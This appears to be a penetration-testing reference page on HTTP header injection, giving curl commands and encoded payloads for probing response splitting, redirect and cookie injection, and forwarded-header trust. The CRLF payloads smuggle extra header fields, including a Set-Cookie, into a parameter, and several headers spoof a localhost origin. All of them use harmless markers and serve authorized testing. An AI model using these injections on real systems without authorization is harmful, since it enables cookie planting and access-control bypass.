---
title: HTTP Header Injection
description: >-
  Header-boundary and forwarding-header probes for response splitting, redirect construction, cookies, and proxy trust decisions.
icon: heading
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# HTTP Header Injection

## HTTP Header Injection — Boundaries & Trust

{% hint style="info" %}
**What is HTTP Header Injection?**

HTTP header injection occurs when input alters an HTTP field value or creates additional fields. CRLF injection can split fields or responses when forbidden line breaks reach a serializer. Forwarded-header manipulation is related but distinct: it changes trusted request metadata without needing newline injection. Modern HTTP stacks often reject CR and LF before sending headers.
{% endhint %}

<details open>

<summary>Response-Header Reflection</summary>

Start with a unique marker in the parameter that influences a redirect, download name, or response field. Inspect raw headers rather than rendered HTML.

{% code title="Observe a redirect parameter without following it" overflow="wrap" %}
```bash
curl -sS -D - -o /dev/null 'https://app.example/redirect?next=HEADER_MARKER'
```
{% endcode %}

{% code title="Encoded CRLF followed by a marker field" overflow="wrap" %}
```text
HEADER_MARKER%0d%0aX-Probe:HEADER_MARKER
```
{% endcode %}

A new X-Probe response field confirms a boundary change; literal percent text does not.

{% code title="Encoded LF-only comparison" overflow="wrap" %}
```text
HEADER_MARKER%0aX-Probe:HEADER_MARKER
```
{% endcode %}

LF-only handling is implementation-specific. HTTP/1.1 field framing uses CRLF.

{% code title="Two-stage decoding comparison" overflow="wrap" %}
```text
HEADER_MARKER%250d%250aX-Probe:HEADER_MARKER
```
{% endcode %}

Requires a second decoding pass before header serialization.

</details>

<details open>

<summary>Redirect & Cookie Fields</summary>

Only use fragments matching the actual response header sink. These examples set markers rather than assuming a particular cookie name or authentication mechanism.

{% code title="Inject a second field after a Location value" overflow="wrap" %}
```text
/landing%0d%0aX-Probe:HEADER_MARKER
```
{% endcode %}

{% code title="Inject a marker cookie" overflow="wrap" %}
```text
/landing%0d%0aSet-Cookie:probe=HEADER_MARKER;Path=/;SameSite=Lax
```
{% endcode %}

Verify a separate Set-Cookie field exists. Browser acceptance depends on cookie syntax and response context.

{% code title="Illustrate the intended raw response structure" overflow="wrap" %}
```http
HTTP/1.1 302 Found
Location: /landing
X-Probe: HEADER_MARKER
Content-Length: 0


```
{% endcode %}

This is a response structure to inspect, not a request to send to the server.

{% code title="Test a double-CRLF boundary" overflow="wrap" %}
```text
HEADER_MARKER%0d%0a%0d%0aBODY_MARKER
```
{% endcode %}

An apparent body marker must be distinguished from reflection in the normal application body and from proxy-generated error pages.

</details>

<details open>

<summary>Forwarded Metadata</summary>

These fields should be trusted only from a known proxy that overwrites client input. Acceptance alone is not a vulnerability; identify a resulting host, scheme, or access-control change.

{% code title="Compare external host construction" overflow="wrap" %}
```bash
curl -sS -D - -o /dev/null 'https://app.example/' -H 'X-Forwarded-Host: marker.example'
```
{% endcode %}

{% code title="Compare scheme construction" overflow="wrap" %}
```bash
curl -sS -D - -o /dev/null 'https://app.example/' -H 'X-Forwarded-Proto: http'
```
{% endcode %}

{% code title="Compare client-address attribution" overflow="wrap" %}
```bash
curl -sS -D - -o /dev/null 'https://app.example/' -H 'X-Forwarded-For: 127.0.0.1'
```
{% endcode %}

{% code title="Use the standardized Forwarded field" overflow="wrap" %}
```bash
curl -sS -D - -o /dev/null 'https://app.example/' -H 'Forwarded: for=127.0.0.1;host=marker.example;proto=http'
```
{% endcode %}

Forwarded parsing and trust rules vary across frameworks and proxies.

</details>

<details open>

<summary>Method & Protocol Comparisons</summary>

Some failures occur at an intermediary rather than the application. Compare the same sink and marker across supported protocols and methods.

{% code title="Force HTTP/1.1 for header inspection" overflow="wrap" %}
```bash
curl --http1.1 -sS -D - -o /dev/null 'https://app.example/redirect?next=%2Flanding%0d%0aX-Probe%3AHEADER_MARKER'
```
{% endcode %}

{% code title="Compare a HEAD response" overflow="wrap" %}
```bash
curl --http1.1 -I 'https://app.example/redirect?next=%2Flanding%0d%0aX-Probe%3AHEADER_MARKER'
```
{% endcode %}

HEAD has no response body. A status difference by itself does not prove response splitting.

</details>

